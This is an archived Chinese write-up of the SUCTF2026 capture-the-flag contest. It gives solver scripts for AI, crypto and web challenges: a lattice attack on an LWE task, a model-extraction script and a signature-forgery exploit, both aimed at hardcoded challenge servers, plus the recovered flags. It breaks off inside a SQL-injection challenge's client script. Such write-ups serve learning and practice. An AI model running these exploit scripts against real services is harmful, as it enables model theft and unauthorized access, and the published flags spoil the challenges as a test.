---
title: SUCTF2026 WriteUp
author: HvAng
blog_name: HvAng's Nests
blog_url: https://hvang10.github.io/
source_url: https://hvang10.github.io/2026/03/17/SUCTF2026-WriteUp
published_at: '2026-03-17'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags:
- Web-learn
summary: AI SU_babyAI It seems like something is missing. import torchimport torch.nn as nnimport randomFLAG = b"SUCTF{fake_flag_xxx}"q
  = 1000000007n = len(FLAG) m = 15c...
license: 版权归原作者所有
content_hash: sha256:6cb83ef75ba9f697ffabf113cada98400fdcdab677faa678aec965216eb4c012
---

> **原文标题**：SUCTF2026 WriteUp
> **作者 / 博客**：HvAng（[HvAng's Nests](https://hvang10.github.io/)）
> **原文链接**：<https://hvang10.github.io/2026/03/17/SUCTF2026-WriteUp>
> **发布日期**：2026-03-17 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# AI

## SU_babyAI

> It seems like something is missing.

```py
import torch
import torch.nn as nn
import random

FLAG = b"SUCTF{fake_flag_xxx}"
q = 1000000007
n = len(FLAG)
m = 15

class ModuloNet(nn.Module):
    def __init__(self, n_in, m_out):
        super().__init__()

        self.conv = nn.Conv1d(1, 1, 3, stride=2, bias=False)
        conv_out_size = (n_in - 3) // 2 + 1

        self.fc = nn.Linear(conv_out_size, m_out, bias=False)

def generate_task():
    model = ModuloNet(n, m)

    with torch.no_grad():
        model.conv.weight.copy_(torch.randint(0, q, model.conv.weight.shape, dtype=torch.float32))
        model.fc.weight.copy_(torch.randint(0, q, model.fc.weight.shape, dtype=torch.float32))

    torch.save(model.state_dict(), "model.pth")

    w_conv = model.conv.weight.squeeze().long().tolist()
    w_fc = model.fc.weight.long().tolist()

    x_data = list(FLAG)

    conv_out = []
    for i in range((n - 3) // 2 + 1):
        window = x_data[i*2 : i*2+3]
        val = sum(w * x for w, x in zip(w_conv, window))
        conv_out.append(val)

    Y = []
    for i in range(m):
        val = sum(w * x for w, x in zip(w_fc[i], conv_out))
        noise = random.randint(-160, 160)
        Y.append((val + noise) % q)

    print(f"n = {n}")
    print(f"m = {m}")
    print(f"q = {q}")
    print(f"Y = {Y}")

if __name__ == "__main__":
    generate_task()

'''
n = 41
m = 15
q = 1000000007
Y = [776038603, 454677179, 277026269, 279042526, 78728856, 784454706, 29243312, 291698200, 137468500, 236943731, 733036662, 421311403, 340527174, 804823668, 379367062]
'''
```

在深度学习中，如果没有类似 ReLU、Sigmoid 这样的非线性激活函数，无论叠加多少层卷积层 (Conv1d) 或全连接层 (Linear)，并且 bias=False，其正向传播的本质都可以完全坍缩、折叠成一次普通的矩阵乘法。我们可以将这两层网络等效为一个二维系数矩阵 M15×41M_{15 \times 41}M15×41​

对于输入列向量 XXX（即 Flag 的 ASCII 码），网络的前向传播等价于：$$ Output = M \times X $$

观察源码最后的输出处理：

```py
Pythonnoise = random.randint(-160, 160)
Y.append((val + noise) % q)
```

每次输出都加上了 [−160,160][-160, 160][−160,160] 范围的小噪音，并对大素数 q=1000000007q = 1000000007q=1000000007 取模，得到最终的数组 Y15Y_{15}Y15​，也就是 `LWE`

Y≡M×X+E(modq)Y \equiv M \times X + E \pmod q
Y≡M×X+E(modq)

MMM 是我们通过网络权重推导出的 15×4115 \times 4115×41 等效系数矩阵
XXX 是 41 个字符的 FLAG。已知 `SUCTF{}`，实际未知数为 34 个。
EEE 是范围在 [−160,160][-160, 160][−160,160] 之间的噪音向量

剔除噪音 EEE，需要利用 `Kannan` 嵌入法 (`Kannan's Embedding`) 将 `LWE` 转化为最近向量问题 (CVP) 构建晶格，并通过 `LLL` 算法 寻找最短向量（SVP）

为了确保 `LLL` 算法 100% 收敛找到最短向量，必须运用两个关键的格优化技巧：
中心平移 (Center Shift)：将未知数 XXX 从 [32,126][32, 126][32,126] 平移到 [−47,47][-47, 47][−47,47]（减去 ASCII 中心值 79），极大降低目标向量的范数

方差配平 (Weight Balancing)：平移后的未知数最大约 47，而噪音最大为 160。我们在对角矩阵中将未知数权重放大 3 倍（3×47≈1413 \times 47 \approx 1413×47≈141），使其在格中的地位（方差）与噪音相近。

提取网络权重:

```py
import torch
import torch.nn as nn
import json

class ModuloNet(nn.Module):
    def __init__(self, n_in, m_out):
        super().__init__()
        self.conv = nn.Conv1d(1, 1, 3, stride=2, bias=False)
        self.fc = nn.Linear((n_in - 3) // 2 + 1, m_out, bias=False)

model = ModuloNet(41, 15)
model.load_state_dict(torch.load("model.pth", map_location="cpu"))

with open("weights.json", "w") as f:
    json.dump({"w_conv": model.conv.weight.squeeze().long().tolist(),
               "w_fc": model.fc.weight.long().tolist()}, f)
print("[+] 权重已成功导出至 weights.json")
```

```py
# sage
import json
from sage.all import matrix, ZZ

with open("weights.json", "r") as f:
    data = json.load(f)
    w_conv, w_fc = data["w_conv"], data["w_fc"]

n, m, q = 41, 15, 1000000007
Y = [776038603, 454677179, 277026269, 279042526, 78728856, 784454706, 29243312,
     291698200, 137468500, 236943731, 733036662, 421311403, 340527174, 804823668, 379367062]

# 1. 拍平神经网络为 M[15][41] 矩阵
M = [[0] * n for _ in range(m)]
for i in range(m):
    for j in range((n - 3) // 2 + 1):
        coef = w_fc[i][j]
        M[i][j*2]   = (M[i][j*2]   + coef * w_conv[0]) % q
        M[i][j*2+1] = (M[i][j*2+1] + coef * w_conv[1]) % q
        M[i][j*2+2] = (M[i][j*2+2] + coef * w_conv[2]) % q

# 2. 已知位预处理与中心平移
prefix, suffix = b"SUCTF{", b"}"
known_idx = list(range(len(prefix))) + [n - 1]
unk_idx = [i for i in range(n) if i not in known_idx]
U = len(unk_idx)

flag_known = [0] * n
for k in range(len(prefix)): flag_known[k] = prefix[k]
flag_known[-1] = suffix[0]

SHIFT = 79 # ASCII范围中心

target = [0] * m
for i in range(m):
    known_sum = sum(M[i][k] * flag_known[k] for k in known_idx)
    shift_sum = sum(M[i][k] * SHIFT for k in unk_idx)
    target[i] = (Y[i] - known_sum - shift_sum) % q

# 3. Kannan Embedding 构建格
W_x = 3    # 未知数放大倍率 (3 * 47 ≈ 141)
W_t = 160  # 目标常数标识量级 (匹配噪音上限 160)
dim = U + m + 1
B = matrix(ZZ, dim, dim)

for i in range(U):
    B[i, i] = W_x
    for j in range(m): B[i, U + j] = M[j][unk_idx[i]]
for j in range(m): B[U + j, U + j] = q
for j in range(m): B[-1, U + j] = -target[j]
B[-1, -1] = W_t

# 4. LLL 约化提取最短向量
print("[*] 正在执行 LLL 格基约化...")
B_red = B.LLL()

for row in B_red:
    if abs(row[-1]) == W_t:
        sign = 1 if row[-1] == W_t else -1
        try:
            flag_chars = []
            for i in range(U):
                val = row[i] * sign
                assert val % W_x == 0
                x_real = (val // W_x) + SHIFT
                assert 32 <= x_real <= 126
                flag_chars.append(chr(x_real))
            print("\n[🎉] 完美剥离噪音，成功解出 FLAG: ")
            print("SUCTF{" + "".join(flag_chars) + "}")
            break
        except AssertionError:
            continue
else:
    print("[-] 未能找到符合条件的短向量。")
# SUCTF{PyT0rch_m0del_c4n_h1d3_LWE_pr0bl3m}
```

## SU_theif

> 老师布置了一道课后作业，小S很早就写完了并且部署好了，小U很懒惰，不想写想直接抄小S的，但是小S不让，所以请你帮帮他，注意了这件事情不合规所以不要和任何人说

```py
from flask import Flask, request, jsonify, render_template
import torch
import torch.nn as nn
import torch.optim as optim
import torchvision.models as models
import torchvision.datasets as datasets
import torchvision.transforms as transforms
from torch.utils.data import DataLoader, Subset, Dataset
import base64
import io
import numpy as np
import os
app = Flask(__name__)

class Net(nn.Module):

    def __init__(self):
        super(Net, self).__init__()
        self.linear = nn.Linear(256, 256)
        self.conv=nn.Conv2d(1, 1, (3, 3), stride=1)

        self.conv1=nn.Conv2d(1, 1, (2, 2), stride=2)

    def forward(self, x):
        x = nn.functional.pad(x, (2, 0, 2, 0), mode='constant', value=0)
        x = self.conv(x)
        x = self.conv1(x)
        x = x.view(-1)
        x = self.linear(x)
        return x

device = torch.device("cuda" if torch.cuda.is_available() else "cpu")
model = Net().to(device)
model.load_state_dict(torch.load('/app/model.pth', weights_only=True, map_location=device))

user_model = Net().to(device)

@app.route('/')
def index():
    return render_template('index.html')

@app.route('/predict', methods=['POST'])
def predict():
    if 'image' not in request.json:
        return jsonify({'error': '没有提供图像'}), 400

    try:
        image_data = request.json['image']
        tensor_back = torch.tensor(image_data).to(device)

        with torch.no_grad():
            outputs = model(tensor_back)

        return jsonify({'prediction': outputs.tolist()})

    except Exception as e:
        return jsonify({'error': str(e)}), 500

@app.route('/flag', methods=['POST'])
def flag():
    if 'model' not in request.json:
        return jsonify({'error': '没有提供模型文件'}), 400

    try:
        model_data = base64.b64decode(request.json['model'])
        model_file = io.BytesIO(model_data)
        user_model.load_state_dict(torch.load(model_file, weights_only=True, map_location=device))

        threshold_weight = 0.0005
        threshold_bias = 0.005

        for i, (param, user_param) in enumerate(zip(model.parameters(), user_model.parameters())):

            if param.dim() == 2:
                if torch.any(~(abs(param - user_param) <= threshold_weight)):
                    return jsonify({'error': f'Layer weight difference too large at layer {i}'}), 400
            elif param.dim() == 1:
                if torch.any(~(abs(param - user_param) <= threshold_bias)):
                    return jsonify({'error': f'Layer bias difference too large at layer {i}'}), 400

        with open('/app/flag', 'r') as f:
            flag = f.read()
        return jsonify({'flag': f'Here is your flag: {flag}'})

    except Exception as e:
        return jsonify({'error': str(e)}), 500

if __name__ == '__main__':
    app.run(host="0.0.0.0", port=8080)
```

关键漏洞在：

- 服务端只校验了 2 维参数和 1 维参数（也就是 linear.weight 和各 bias）
- 4 维卷积权重完全没有被检查（conv.weight、conv1.weight）

直接提交 `model_base.pth` 会失败，报第 0 层（linear.weight）差异过大。所以正确做法是：

1. 保留 base 模型的卷积层
2. 调用 `/predict` 收集随机输入 x 与输出 y
3. 用 base 卷积层把 x 映射成特征 z
4. 通过最小二乘一次性解出线性层参数：y ≈ Wz + b
5. 把求得的 W、b 写回模型后提交 `/flag`

```py
import argparse
import base64
import io
import time

import requests
import torch
import torch.nn as nn

class Net(nn.Module):
    def __init__(self):
        super().__init__()
        self.linear = nn.Linear(256, 256)
        self.conv = nn.Conv2d(1, 1, (3, 3), stride=1)
        self.conv1 = nn.Conv2d(1, 1, (2, 2), stride=2)

    def forward(self, x):
        x = nn.functional.pad(x, (2, 0, 2, 0), mode="constant", value=0)
        x = self.conv(x)
        x = self.conv1(x)
        x = x.view(-1)
        x = self.linear(x)
        return x

def query_predict(session, base_url, x, retries=8, initial_wait=0.2):
    payload = {"image": x.tolist()}
    wait = initial_wait

    for _ in range(retries):
        try:
            response = session.post(
                base_url + "/predict", json=payload, timeout=20)
            if response.status_code == 200:
                data = response.json()
                if "prediction" in data:
                    return torch.tensor(data["prediction"], dtype=torch.float32)
        except requests.RequestException:
            pass

        time.sleep(wait)
        wait *= 1.5

    return None

def submit_model(session, base_url, model):
    model_buffer = io.BytesIO()
    torch.save(model.state_dict(), model_buffer)
    model_b64 = base64.b64encode(model_buffer.getvalue()).decode()

    response = session.post(
        base_url + "/flag", json={"model": model_b64}, timeout=30)
    return response.status_code, response.text

def main():
    parser = argparse.ArgumentParser(description="SU_theif solver")
    parser.add_argument(
        "--url", default="http://1.95.113.59:10003", help="Challenge base URL")
    parser.add_argument("--samples", type=int, default=700,
                        help="Number of queries for least squares")
    parser.add_argument("--seed", type=int, default=0, help="Random seed")
    args = parser.parse_args()

    torch.manual_seed(args.seed)

    model = Net()
    base_state = torch.load(
        "model_base.pth", map_location="cpu", weights_only=True)
    model.load_state_dict(base_state)

    session = requests.Session()

    x_rows = []
    y_rows = []

    print(f"[+] Collecting {args.samples} samples from {args.url}")
    attempts = 0
    max_attempts = args.samples * 20

    while len(x_rows) < args.samples and attempts < max_attempts:
        attempts += 1
        x = torch.randn(1, 1, 32, 32)

        with torch.no_grad():
            z = nn.functional.pad(x, (2, 0, 2, 0), mode="constant", value=0)
            z = model.conv(z)
            z = model.conv1(z)
            z = z.view(-1)

        y = query_predict(session, args.url, x)
        if y is None:
            continue

        x_rows.append(torch.cat([z, torch.ones(1)], dim=0))
        y_rows.append(y)

        if len(x_rows) % 100 == 0:
            print(
                f"    collected: {len(x_rows)}/{args.samples} (attempts={attempts})")

    if len(x_rows) < args.samples:
        print(
            f"[-] Failed to collect enough samples: {len(x_rows)}/{args.samples}")
        return

    print("[+] Solving linear parameters with least squares")
    x_matrix = torch.stack(x_rows)  # (N, 257)
    y_matrix = torch.stack(y_rows)  # (N, 256)

    solution = torch.linalg.lstsq(x_matrix, y_matrix).solution  # (257, 256)
    recovered_w = solution[:256, :].T.contiguous()  # (256, 256)
    recovered_b = solution[256, :].contiguous()  # (256,)

    with torch.no_grad():
        model.linear.weight.copy_(recovered_w)
        model.linear.bias.copy_(recovered_b)

    print("[+] Submitting recovered model")
    status_code, body = submit_model(session, args.url, model)
    print(status_code)
    print(body)

if __name__ == "__main__":
    main()
# SUCTF{n0t_4ll_h1st0ry_t3lls_th3_truth_6a4e2b8d}
```

# Crypto

## SU_RSA

> This is an RSA challenge

```py
from Crypto.Util.number import *
flag = b'******'
m = bytes_to_long(flag)
bits = 1024
delta = 0.08
gamma = 0.39
delta0 = 0.33

p = getPrime(bits // 2)
q = getPrime(bits // 2)
N = p * q
d = getPrime(int(bits*delta0))
phi = (p-1)*(q-1)
e = inverse(d,phi)
S = p + q - (p + q) % (2**int(bits * gamma))
c = pow(m,e,N)

print("N =",N)
print("e =",e)
print("c =",c)
print("S =",S)

"""
N = 92365041570462372694496496651667282908316053786471083312533551094859358939662811192309357413068144836081960414672809769129814451275108424713386238306177182140825824252259184919841474891970355752207481543452578432953022195722010812705782306205731767157651271014273754883051030386962308159187190936437331002989
e = 11633089755359155730032854124284730740460545725089199775211869030086463048569466235700655506823303064222805939489197357035944885122664953614035988089509444102297006881388753631007277010431324677648173190960390699105090653811124088765949042560547808833065231166764686483281256406724066581962151811900972309623
c = 49076508879433623834318443639845805924702010367241415781597554940403049101497178045621761451552507006243991929325463399667338925714447188113564536460416310188762062899293650186455723696904179965363708611266517356567118662976228548528309585295570466538477670197066337800061504038617109642090869630694149973251
S = 19240297841264250428793286039359194954582584333143975177275208231751442091402057804865382456405620130960721382582620473853285822817245042321797974264381440
"""
```

`p+q`的**高位泄露**

p+q=S+x0p + q = S + x_0p+q=S+x0​
e⋅d=k⋅ϕ(N)+1e \cdot d = k \cdot \phi(N) + 1e⋅d=k⋅ϕ(N)+1
ϕ(N)=N−(p+q)+1=N−S−x0+1\phi(N) = N - (p+q) + 1 = N - S - x_0 + 1ϕ(N)=N−(p+q)+1=N−S−x0​+1
A=N−S+1A = N - S + 1A=N−S+1
e⋅d=k⋅(A−x0)+1e \cdot d = k \cdot (A - x_0) + 1e⋅d=k⋅(A−x0​)+1
k⋅(A−x0)+1≡0(mode)k \cdot (A - x_0) + 1 \equiv 0 \pmod ek⋅(A−x0​)+1≡0(mode)
f(k,x0)=k⋅(A−x0)+1≡0(mode)f(k, x_0) = k \cdot (A - x_0) + 1 \equiv 0 \pmod ef(k,x0​)=k⋅(A−x0​)+1≡0(mode)

k 的大小近似等于 d，直接跑二元 copper 的板子出不来。因为 e 不是素数，所以 `Zmod(e)` 存在零因子，它不是一个整环，简单修复一下代码

```py
# sage
from sage.all import *
from Crypto.Util.number import *
import itertools

def small_roots(f, bounds, m=1, d=None):
    if not d:
        d = f.degree()

    R = f.base_ring()
    N = R.cardinality()

    # ================= 修复非整环报错 =================
    lm = f.monomials()[0]
    lc = f.monomial_coefficient(lm)
    inv_lc = inverse(lc, N)
    f = f * inv_lc
    f = f.change_ring(ZZ)
    # ============================================

    G = Sequence([], f.parent())
    for i in range(m + 1):
        base = N ^ (m - i) * f ^ i
        for shifts in itertools.product(range(d), repeat=f.nvariables()):
            g = base * prod(map(power, f.variables(), shifts))
            G.append(g)

    B, monomials = G.coefficient_matrix()
    # B, monomials = G.coefficients_monomials()
    monomials = vector(monomials)

    factors = [monomial(*bounds) for monomial in monomials]
    for i, factor in enumerate(factors):
        B.rescale_col(i, factor)

    B = B.dense_matrix().LLL()

    B = B.change_ring(QQ)
    for i, factor in enumerate(factors):
        B.rescale_col(i, 1 / factor)

    H = Sequence([], f.parent().change_ring(QQ))
    for h in filter(None, B * monomials):
        H.append(h)
        I = H.ideal()
        if I.dimension() == -1:
            H.pop()
        elif I.dimension() == 0:
            roots = []
            for root in I.variety(ring=ZZ):
                root = tuple(R(root[var]) for var in f.variables())
                roots.append(root)
            return roots

    return []

N = 92365041570462372694496496651667282908316053786471083312533551094859358939662811192309357413068144836081960414672809769129814451275108424713386238306177182140825824252259184919841474891970355752207481543452578432953022195722010812705782306205731767157651271014273754883051030386962308159187190936437331002989
e = 11633089755359155730032854124284730740460545725089199775211869030086463048569466235700655506823303064222805939489197357035944885122664953614035988089509444102297006881388753631007277010431324677648173190960390699105090653811124088765949042560547808833065231166764686483281256406724066581962151811900972309623
c = 49076508879433623834318443639845805924702010367241415781597554940403049101497178045621761451552507006243991929325463399667338925714447188113564536460416310188762062899293650186455723696904179965363708611266517356567118662976228548528309585295570466538477670197066337800061504038617109642090869630694149973251
S = 19240297841264250428793286039359194954582584333143975177275208231751442091402057804865382456405620130960721382582620473853285822817245042321797974264381440
A = N - S + 1

PR.<k, x> = PolynomialRing(Zmod(e))
f = k * (A - x) + 1
res = small_roots(f, (2^340, 2^400), m = 3, d = 4)
k = int(res[0][0])
x = int(res[0][1])
phi = N - (S + x) + 1
d = inverse(e, phi)
flag = long_to_bytes(pow(c,d,N)).decode()
print(flag)
# SUCTF{congratulation_you_know_small_d_with_hint_factor}
```

## SU_Restaurant

> Well, aren’t there a bit too many cryptography challenges here?

```py
from Crypto.Util.number import *
from Crypto.Util.Padding import *
from random import randint, choice, choices
from hashlib import sha3_512
from base64 import b64encode, b64decode
from secret import flag
import numpy as np
import json
import os
# import pty

H = lambda x: [int(y, 16) for y in [sha3_512(x).hexdigest()[i:i+2] for i in range(0, 128, 2)]]
alphabet = "".join([chr(i) for i in range(33, 127)])

class Point:
    def __init__(self, x):
        if isinstance(x, float):
            raise ValueError("...")
        while not isinstance(x, int):
            x = x.x
        self.x = x

    def __add__(self, other):
        if isinstance(other, int):
            return self.x + other
        return Point(min(self.x, other.x))

    def __radd__(self, other):
        if isinstance(other, int):
            return self.x + other
        return Point(min(self.x, other.x))

    def __mul__(self, other):
        return Point(self.x + other.x)

    def __eq__(self, other):
        return self.x == other.x

    def __repr__(self):
        return f"{self.x}"

    def __int__(self):
        return self.x

class Block:
    def __init__(self, n, m, data=None):
        self.n = n
        self.m = m
        if data and (len(data) != n or len(data[0]) != m):
            raise ValueError("...")
        if data:
            if isinstance(data, Point):
                self.data = [[Point(data[i][j].x) for j in range(m)] for i in range(n)]
            else:
                self.data = [[Point(data[i][j]) for j in range(m)] for i in range(n)]
        else:
            self.data = [[Point(randint(0, 255)) for _ in range(m)] for _ in range(n)]

    def __add__(self, other):
        return Block(self.n, self.m, [[self.data[i][j] + other.data[i][j] for j in range(self.m)] for i in range(self.n)])

    def __mul__(self, other):
        assert self.m == other.n, "😭"
        res = [[Point(511) for _ in range(other.m)] for _ in range(self.n)]
        for i in range(self.n):
            for j in range(other.m):
                for k in range(self.m):
                    res[i][j] = res[i][j] + (self.data[i][k] * other.data[k][j])

        return Block(self.n, other.m, res)

    def __eq__(self, other):
        res = True
        for i in range(self.n):
            for j in range(self.m):
                res = res and self.data[i][j] == other.data[i][j]
        return res

    def __getitem__(self, item):
        return self.data[item]

    def __repr__(self):
        return f"{self.data}"

    def legitimacy(self, lb, rb):
        for i in range(self.n):
            for j in range(self.m):
                if not (lb <= int(self.data[i][j].x) <= rb):
                    return False
        return True

class Restaurant:
    def __init__(self, m, n, k):
        self.m, self.n, self.k = m, n, k
        self.chef = Block(m, k)
        self.cooker = Block(k, n)
        self.fork = self.chef * self.cooker

    def cook(self, msg):
        if isinstance(msg, str):
            msg = msg.encode()
        tmp = H(msg)
        M = Block(self.n, self.m, [[tmp[i * self.m + j] for j in range(self.m)] for i in range(self.n)])
        while True:
            U = Block(self.n, self.k)
            V = Block(self.k, self.m)
            P = self.chef * V
            R = U * self.cooker
            S = U * V
            A = (M * self.chef) + U
            B = (self.cooker * M) + V
            if A != U and B != V:
                break
        return A, B, P, R, S

    def eat(self, msg, A, B, P, R, S):
        if isinstance(msg, str):
            msg = msg.encode()
        tmp = H(msg)
        M = Block(self.n, self.m, [[tmp[i * self.m + j] for j in range(self.m)] for i in range(self.n)])
        Z = (M * self.fork * M) + (M * P) + (R * M) + S
        W = A * B
        legal = A.legitimacy(0, 256) and B.legitimacy(0, 256) and P.legitimacy(0, 256) and R.legitimacy(0, 256) and S.legitimacy(0, 256)
        return W == Z and W != S and legal

banner = """=================================================================
 ____  _   _   ____           _                              _
/ ___|| | | | |  _ \ ___  ___| |_ __ _ _   _ _ __ __ _ _ __ | |_
\___ \| | | | | |_) / _ \/ __| __/ _` | | | | '__/ _` | '_ \| __|
 ___) | |_| | |  _ <  __/\__ \ || (_| | |_| | | | (_| | | | | |_
|____/ \___/  |_| \_\___||___/\__\__,_|\__,_|_|  \__,_|_| |_|\__|
=================================================================
"""

menu = """Do something...
[1] Say to the waiter: "Please give me some food."
[2] Say to the waiter: "Please give me the FLAG!"
[3] Check out
What do you want to do?
>>> """

foodlist = ["Spring rolls", "Red Rice Rolls", "Chencun Rice Noodles", "Egg Tart", "Cha siu bao"]
table = []

def main():
    print(banner)
    SU_Restaurant = Restaurant(8, 8, 7)

    havefork = False
    try:
        while True:
            op = int(input(menu))
            if op == 1:
                if len(table) == 2:
                    print("You're full and don't want to order more...")
                    continue
                foodname = choice(foodlist)
                while foodname in table:
                    foodname = choice(foodlist)
                print(f'The waiter says: "Here is your {foodname}!"')
                table.append(foodname)
                A, B, P, R, S = SU_Restaurant.cook(foodname)
                print(f'A = {A}\nB = {B}\nP = {P}\nR = {R}\nS = {S}')

            elif op == 2:
                Fo0dN4mE = "".join(choices(alphabet, k=36))
                print(f'The waiter says: "Please make {Fo0dN4mE} for me!"')
                res = json.loads(input(">>> "))
                r1 = np.linalg.matrix_rank(np.array(res["A"]))
                r2 = np.linalg.matrix_rank(np.array(res["B"]))
                r3 = np.linalg.matrix_rank(np.array(res["P"]))
                r4 = np.linalg.matrix_rank(np.array(res["R"]))
                r5 = np.linalg.matrix_rank(np.array(res["S"]))

                if r1 < 7 or r2 < 7 or r3 < 8 or r4 < 8 or r5 < 8:
                    print('The waiter says: "These are illegal food ingredients"')
                    continue

                A = Block(8, 7, res["A"])
                B = Block(7, 8, res["B"])
                P = Block(8, 8, res["P"])
                R = Block(8, 8, res["R"])
                S = Block(8, 8, res["S"])
                if SU_Restaurant.eat(Fo0dN4mE, A, B, P, R, S):
                    print(f'The waiter says: "Here is the FLAG: {flag}"')
                else:
                    print('The waiter says: "This is not what I wanted!"')
                    exit(0)

            elif op == 3:
                print('The waiter says: "Welcome to our restaurant next time!"')
                break
            else:
                print("Invalid option!")
    except:
        print("Something wrong...")
        exit(0)

if __name__ == "__main__":
    main()
```

题目实现了一个类似于**热带半环数字签名**的协议，但我们可以通过巧妙构造矩阵，在完全不知道密钥（即代码中的 fork 或 F）的情况下伪造合法的签名

在代码自定义的 Point 和 Block 类中，重载了加法和乘法：
加法 (+)：取两个数的最小值 min⁡(x,y)\min(x, y)min(x,y)
乘法 (*)：取两个数的一般加法 x+yx + yx+y

在验证逻辑 eat() 中，服务器要求我们提供 A,B,P,R,SA, B, P, R, SA,B,P,R,S 五个矩阵，使得：$$W = A \times B = M \times F \times M + M \times P + R \times M + S = Z$$且满足 W≠SW \neq SW=S 以及所有矩阵为满秩（常规线性代数意义下的秩）。因为加法是取最小值，上述等式可以转换为标准数学表达：$$Z_{i,j} = \min(MFM_{i,j}, MP_{i,j}, RM_{i,j}, S_{i,j})$$漏洞点：虽然我们不知道 FFF，但我们可以通过控制 WWW 和其余矩阵，让 ZZZ 的最小值完全不依赖于 MFMMFMMFM。由于 MFMi,j=min⁡k,l(Mi,k+Fk,l+Ml,j)MFM_{i,j} = \min_{k,l} (M_{i,k} + F_{k,l} + M_{l,j})MFMi,j​=mink,l​(Mi,k​+Fk,l​+Ml,j​)，且 F≥0F \ge 0F≥0，因此我们有一个硬性下界：$$MFM_{i,j} \ge \min_k M_{i,k} + \min_l M_{l,j}$$只要我们构造的 Wi,j=min⁡kMi,k+min⁡lMl,jW_{i,j} = \min_k M_{i,k} + \min_l M_{l,j}Wi,j​=mink​Mi,k​+minl​Ml,j​，就能保证 W≤MFMW \le MFMW≤MFM 永远成立。此时，只要让 MPMPMP 或 RMRMRM 等于 WWW，就能在不知道 FFF 的情况下完美控制 ZZZ

设 MMM 的第 iii 行最小值为 R_miniR\_min_iR_mini​，第 jjj 列最小值为 C_minjC\_min_jC_minj​。我们将目标矩阵设为 Wi,j=R_mini+C_minjW_{i,j} = R\_min_i + C\_min_jWi,j​=R_mini​+C_minj​

构造 AAA 和 BBB：我们需要 A×B=WA \times B = WA×B=W，且 A,BA, BA,B 满足常规秩要求（秩为 7）。我们可以利用随机的布尔覆盖矩阵：如果覆盖位为 1，则填入 R_miniR\_min_iR_mini​ 或 C_minjC\_min_jC_minj​；否则填入较大的随机数（如 200）。这样既能保证热带乘积为 WWW，又能保证满秩

构造 SSS：为了满足 W≠SW \neq SW=S 并控制满秩，我们可以让 SSS 几乎等于 WWW，仅在对角线上加 1：Si,j=Wi,jS_{i,j} = W_{i,j}Si,j​=Wi,j​（当 i≠ji \neq ji=j）；Si,i=Wi,i+1S_{i,i} = W_{i,i} + 1Si,i​=Wi,i​+1

构造 PPP：因为对角线上 Si,i>Wi,iS_{i,i} > W_{i,i}Si,i​>Wi,i​，我们需要 MPMPMP 在对角线上提供最小值 Wi,iW_{i,i}Wi,i​。对于每一列 jjj，找到 MMM 在该行的最小值索引 kjk_jkj​，令 Pkj,j=C_minjP_{k_j, j} = C\_min_jPkj​,j​=C_minj​，其余元素填大数（如 200）

构造 RRR：用随机大数（如 200~255）填充 RRR，使其满秩且在取最小值时不产生影响

```py
from pwn import *
import numpy as np
import json
from hashlib import sha3_512

def H(x):
    return [int(y, 16) for y in [sha3_512(x).hexdigest()[i:i+2] for i in range(0, 128, 2)]]

def solve_matrices(foodname):
    tmp = H(foodname.encode())
    M = np.array(tmp).reshape(8, 8)

    # 提取行最小值和列最小值
    R_min = np.min(M, axis=1)
    C_min = np.min(M, axis=0)

    # 构造满秩的 A (8x7) 和 B (7x8)，使其热带乘积等于目标矩阵 W
    while True:
        ZA = np.random.randint(0, 2, (8, 7))
        ZB = np.random.randint(0, 2, (7, 8))
        if np.all(ZA @ ZB > 0):  # 确保热带乘积能完全覆盖
            A = np.where(ZA == 1, R_min[:, None], np.random.randint(200, 255, (8, 7)))
            B = np.where(ZB == 1, C_min[None, :], np.random.randint(200, 255, (7, 8)))
            if np.linalg.matrix_rank(A) == 7 and np.linalg.matrix_rank(B) == 7:
                break

    # 构造满秩的 P (8x8)，使得 MP 的对角线恰好等于 W 的对角线
    while True:
        P = np.random.randint(200, 255, (8, 8))
        for j in range(8):
            k_j = np.argmin(M[j, :])
            P[k_j, j] = int(C_min[j])
        if np.linalg.matrix_rank(P) == 8:
            break

    # 构造满秩的 R (8x8)，使用随机大数
    while True:
        R = np.random.randint(200, 255, (8, 8))
        if np.linalg.matrix_rank(R) == 8:
            break

    # 构造满秩的 S (8x8)，非对角线等于 W，对角线等于 W+1
    W = R_min[:, None] + C_min[None, :]
    S = W.copy()
    np.fill_diagonal(S, np.diag(W) + 1)
    while np.linalg.matrix_rank(S) < 8:
        np.fill_diagonal(S, np.diag(S) + 1)

    payload = {
        "A": A.tolist(),
        "B": B.tolist(),
        "P": P.tolist(),
        "R": R.tolist(),
        "S": [[int(x) for x in row] for row in S]
    }
    return json.dumps(payload)

def exploit():
    HOST = '101.245.107.149'
    PORT = 10020

    log.info(f"Connecting to {HOST}:{PORT}...")
    io = remote(HOST, PORT)

    # 接收菜单并选择选项 2
    io.recvuntil(b">>> ")
    log.info("Sending option 2 (Please give me the FLAG!)")
    io.sendline(b"2")

    # 提取服务端生成的 Fo0dN4mE
    io.recvuntil(b'The waiter says: "Please make ')
    foodname = io.recvuntil(b' for me!"', drop=True).decode()
    log.success(f"Intercepted target foodname: {foodname}")

    # 计算 Payload
    log.info("Calculating tropical matrices...")
    payload_json = solve_matrices(foodname)
    log.success("Payload generated successfully!")

    # 发送 Payload
    io.recvuntil(b">>> ")
    io.sendline(payload_json.encode())

    # 接收并打印最后的结果 (FLAG)
    log.info("Waiting for the waiter's response...")
    response = io.recvall(timeout=3).decode().strip()

    print("\n" + "="*50)
    print("SERVER RESPONSE:")
    print(response)
    print("="*50 + "\n")

    if "flag{" in response or "FLAG:" in response:
        log.success("Pwned! Check the flag above.")
    else:
        log.warning("Did not find flag pattern in response. Check the output.")

if __name__ == '__main__':
    exploit()
# SUCTF{W3lc0m3_t0_SU_R3stAur4nt_n3Xt_t1me!:-)}
```

# Web

## SU_sqli

> Zhou discovered a SQL injection vulnerability. Are you able to compromise the target?

```js
(() => {
  const _s = [
    "L2FwaS9zaWdu",
    "L2FwaS9xdWVyeQ==",
    "UE9TVA==",
    "Y29udGVudC10eXBl",
    "YXBwbGljYXRpb24vanNvbg==",
    "Y3J5cHRvMS53YXNt",
    "Y3J5cHRvMi53YXNt"
  ];
  const _d = (i) => atob(_s[i]);

  const $ = (id) => document.getElementById(id);
  const out = $("out");
  const err = $("err");

  let wasmReady;

  function b64UrlToBytes(s) {
    let t = s.replace(/-/g, "+").replace(/_/g, "/");
    while (t.length % 4) t += "=";
    const bin = atob(t);
